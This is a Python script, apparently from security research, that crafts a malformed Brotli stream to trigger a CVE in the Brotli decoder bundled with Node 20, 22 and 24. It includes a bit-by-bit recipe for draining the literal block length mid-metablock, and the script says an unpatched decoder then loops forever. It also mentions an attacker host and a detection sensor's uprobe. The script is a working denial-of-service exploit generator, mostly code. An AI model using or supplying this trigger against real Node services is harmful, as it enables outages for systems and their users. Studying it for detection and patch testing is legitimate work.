#!/usr/bin/env python3
"""build-trigger-stream.py -- craft a Brotli stream that drains
block_length[0] (literal tree) to 0 mid-metablock with num_block_types[0]==1,
forcing the decoder into DecodeLiteralBlockSwitch -- the exact
function-entry the node2shell_sensor's uprobe matches.

Target: CVE-2026-111497 reachability on Node 20 / 22 / 24, whose bundled
Brotli (1.0.9 / 1.1.0 / 1.2.0) shares the same stream format.

Why pure Python and not an encoder patch: the output is ~17 bytes of
hand-crafted bits. Running it through a modified libbrotlienc buys no
correctness vs. constructing the bits directly, and inherits a large
build dependency. google/brotli v1.1.0 is still cloned at
/opt/brotli-exploit-gen/brotli-src/ on the attacker host as the
authoritative reference for the bit layout, the IC symbol computation
(c/enc/command.h::CombineLengthCodes) and the base/extra-bit tables
(c/enc/command.c::kBrotliInsBase etc.).

Recipe (from decode.c of brotli v1.1.0, cross-checked against PLAN.md
sec 12.2):

  WBITS=16                                                    1 bit  = 0
  Metablock header
    is_last_metablock = 1                                     1 bit  = 1
    is_last_empty     = 0                                     1 bit  = 0
    size_nibbles_code = 2  (--> size_nibbles = 6, 24-bit MLEN) 2 bits = 2
    MLEN_raw = 2^24 - 1    (--> meta_block_remaining_len = 2^24) 24 bits
  NBLTYPES_L = 1 (VarLenUint8 returns 0 then +1)              1 bit  = 0
  NBLTYPES_I = 1                                              1 bit  = 0
  NBLTYPES_D = 1                                              1 bit  = 0
  NPOSTFIX=0, NDIRECT=0                                       6 bits = 0
  context_modes[0] = LSB6 (= 0)                               2 bits = 0
  NTREESL = 1 (VarLenUint8 == 0)                              1 bit  = 0
  NTREESD = 1                                                 1 bit  = 0
  Literal Huffman tree (simple code, 1 symbol)
    HSKIP = 1                                                 2 bits = 1
    NSYM-1 = 0                                                2 bits = 0
    symbol = 0x00                                             8 bits = 0
  IC Huffman tree (simple code, 1 symbol)
    HSKIP = 1                                                 2 bits = 1
    NSYM-1 = 0                                                2 bits = 0
    symbol = 504 (ins_code=23, cp_code=0, use_last_dist=0;
                  verified via CombineLengthCodes)            10 bits = 504
  Distance Huffman tree (simple code, 1 symbol)
    HSKIP = 1                                                 2 bits = 1
    NSYM-1 = 0                                                2 bits = 0
    symbol = 0                                                6 bits = 0
  Command (one, consumes 0 bits for the 1-symbol trees):
    IC symbol      0 bits
    insert extra   24 bits = INSERT_LEN - kBrotliInsBase[23]
                            = (2^24 + 1) - 22594 = 16754623
    copy extra     0 bits (kBrotliCopyExtra[0] = 0)
  Then enough bytes to keep BrotliCheckInputAmount() happy
  (guard_in margin = BROTLI_FAST_INPUT_SLACK = 28 bytes).

Why insert_len = 2^24 + 1 and not 2^24:
  BROTLI_BLOCK_SIZE_CAP = 2^24, so block_length[0] = 2^24 at metablock
  begin. The decoder's literal loop (decode.c ~L1968) is:
      do {
        if (block_length[0] == 0) goto NextLiteralBlock;  // hook target
        emit_literal(); --block_length[0];
      } while (--i != 0);
  After 2^24 iterations block_length[0] is 0 AND i is 1 (then --i==0,
  exit). We need the check at the TOP of a further iteration to see
  block_length[0]==0 BEFORE i hits 0 -- so insert_len must be at
  least 2^24 + 1. Insert class 23 allows up to 22594 + 2^24 - 1 =
  16799809; 2^24 + 1 = 16777217 fits.

Output:
  demo/trigger-literal.br  (~45 bytes of crafted header + padding)
"""
import argparse, hashlib, os, sys

# --- bit writer: Brotli stores bits LSB-first within each byte ----------

class BitBuf:
    __slots__ = ("buf", "bit")
    def __init__(self):
        self.buf = bytearray()
        self.bit = 0  # next bit position in self.buf[-1], 0..7

    def write(self, nbits: int, value: int) -> None:
        assert 0 <= nbits, nbits
        assert value >> nbits == 0, (nbits, hex(value))
        while nbits:
            if self.bit == 0:
                self.buf.append(0)
            take = min(8 - self.bit, nbits)
            chunk = value & ((1 << take) - 1)
            self.buf[-1] |= chunk << self.bit
            self.bit = (self.bit + take) & 7
            value >>= take
            nbits -= take

    def pad_to_byte(self) -> None:
        if self.bit:
            self.bit = 0


# --- constants pinned to google/brotli v1.1.0 ---------------------------

# c/enc/command.c: kBrotliInsBase[23] / kBrotliInsExtra[23]
INS_BASE_23   = 22594
INS_EXTRA_23  = 24
# c/enc/command.c: kBrotliCopyBase[0] / kBrotliCopyExtra[0]
CP_BASE_0     = 2
CP_EXTRA_0    = 0
# decode.c: BROTLI_BLOCK_SIZE_CAP
BLOCK_CAP     = 1 << 24


def _combine_length_codes(inscode: int, copycode: int, use_last_distance: bool) -> int:
    """Line-for-line transcription of brotli v1.1.0 c/enc/command.h::
    CombineLengthCodes. Returns the IC symbol for the alphabet of 704."""
    bits64 = (copycode & 0x7) | ((inscode & 0x7) << 3)
    if use_last_distance and inscode < 8 and copycode < 16:
        return bits64 if copycode < 8 else (bits64 | 64)
    offset = 2 * ((copycode >> 3) + 3 * (inscode >> 3))
    offset = (offset << 5) + 0x40 + ((0x520D40 >> offset) & 0xC0)
    return offset | bits64


IC_SYMBOL = _combine_length_codes(23, 0, False)  # 504
assert IC_SYMBOL == 504, IC_SYMBOL
assert IC_SYMBOL < 704


def build_literal_trigger(mlen: int = BLOCK_CAP,
                          insert_len: int = BLOCK_CAP + 1,
                          pad_bytes: int = 64) -> bytes:
    """Build the trigger stream per the recipe in the module docstring."""
    if not (1 <= mlen <= BLOCK_CAP):
        raise ValueError(f"mlen out of range: {mlen}")
    # Insert class 23 covers [22594, 22594 + 2^24 - 1].
    if not (INS_BASE_23 <= insert_len <= INS_BASE_23 + (1 << INS_EXTRA_23) - 1):
        raise ValueError(f"insert_len {insert_len} outside insert-class-23 range")
    # Must be strictly larger than BLOCK_CAP so block_length[0]==0 is seen at
    # the top of the loop while i > 0.
    if insert_len <= BLOCK_CAP:
        raise ValueError("insert_len must exceed BROTLI_BLOCK_SIZE_CAP")

    b = BitBuf()

    # Stream header -- DecodeWindowBits path "n==0" -> WBITS=16.
    b.write(1, 0)

    # Metablock length header -- DecodeMetaBlockLength.
    b.write(1, 1)                        # is_last_metablock
    b.write(1, 0)                        # is_last_empty
    b.write(2, 2)                        # size_nibbles_code=2 -> 6 nibbles
    b.write(24, mlen - 1)                # 24-bit MLEN_raw ; +1 inside decoder

    # BEFORE_COMPRESSED_METABLOCK_HEADER: 3 x NBLTYPES via VarLenUint8.
    # VarLenUint8 == 0 is encoded as a single bit `0`; decoder then
    # adds +1, yielding num_block_types[tree] = 1.
    b.write(1, 0)                        # NBLTYPES_L = 1
    b.write(1, 0)                        # NBLTYPES_I = 1
    b.write(1, 0)                        # NBLTYPES_D = 1

    # METABLOCK_HEADER_2: 6 bits packing NPOSTFIX (low 2) + NDIRECT (high 4).
    b.write(6, 0)                        # NPOSTFIX=0, NDIRECT=0

    # Context modes: 2 bits * NBLTYPES_L (=1). Mode 0 = LSB6.
    b.write(2, 0)

    # Context map L (CONTEXT_MAP_1). DecodeContextMap reads num_htrees via
    # VarLenUint8; value 0 -> NTREESL=1 and the function returns before
    # emitting any Huffman code.
    b.write(1, 0)                        # NTREESL = 1

    # Context map D (CONTEXT_MAP_2) -- parsed BEFORE the tree groups.
    b.write(1, 0)                        # NTREESD = 1

    # Tree groups (BROTLI_STATE_TREE_GROUP loop_counter 0..2):
    #   0 -> literal (alphabet 256,  max_bits 8)
    #   1 -> insert_copy (alphabet 704, max_bits 10)
    #   2 -> distance (alphabet 64 for NPOSTFIX=0/NDIRECT=0, max_bits 6)
    # Each group has NTREESL / NBLTYPES_I / NTREESD trees (=1 each).
    # Simple-code encoding: HSKIP=1, NSYM-1=0, one max_bits-wide symbol.
    b.write(2, 1); b.write(2, 0); b.write(8,  0x00)       # literal tree
    b.write(2, 1); b.write(2, 0); b.write(10, IC_SYMBOL)  # IC tree
    b.write(2, 1); b.write(2, 0); b.write(6,  0)          # distance tree

    # ---- metablock body: one command -------------------------------------
    # IC Huffman symbol: 0 bits (1-symbol tree).
    # Insert extra bits: 24 for class 23.
    extra = insert_len - INS_BASE_23
    b.write(INS_EXTRA_23, extra)
    # Copy extra bits: 0 for copy class 0.
    # (We never actually reach the copy -- block_length[0] drains to 0
    # during the insert, decoder calls DecodeLiteralBlockSwitch, hook fires,
    # unpatched decoder loops forever on it.)

    # Pad to byte boundary, then append zero bytes so BrotliCheckInputAmount
    # (guard_in = last_in - 27) stays satisfied while the literal loop runs.
    b.pad_to_byte()
    b.buf.extend(b"\x00" * pad_bytes)

    return bytes(b.buf)


def main() -> int:
    ap = argparse.ArgumentParser(description=__doc__.split("\n\n", 1)[0])
    here = os.path.dirname(os.path.abspath(__file__))
    ap.add_argument("-o", "--output",
                    default=os.path.join(here, "trigger-literal.br"))
    ap.add_argument("--mlen", type=int, default=BLOCK_CAP,
                    help="metablock MLEN (default 2^24)")
    ap.add_argument("--insert-len", type=int, default=BLOCK_CAP + 1,
                    help="literal count in the single command "
                         "(must be > 2^24 and <= 22594+2^24-1; default 2^24+1)")
    ap.add_argument("--pad", type=int, default=64,
                    help="trailing zero bytes (default 64, must be >=28)")
    args = ap.parse_args()

    if args.pad < 28:
        print("warn: pad < 28 may trip BrotliCheckInputAmount early",
              file=sys.stderr)

    data = build_literal_trigger(args.mlen, args.insert_len, args.pad)
    with open(args.output, "wb") as f:
        f.write(data)
    print(f"[+] wrote {args.output}  ({len(data)} bytes)")
    print(f"[+] sha256: {hashlib.sha256(data).hexdigest()}")
    print(f"[+] hex:    {data.hex()}")
    return 0


if __name__ == "__main__":
    sys.exit(main())
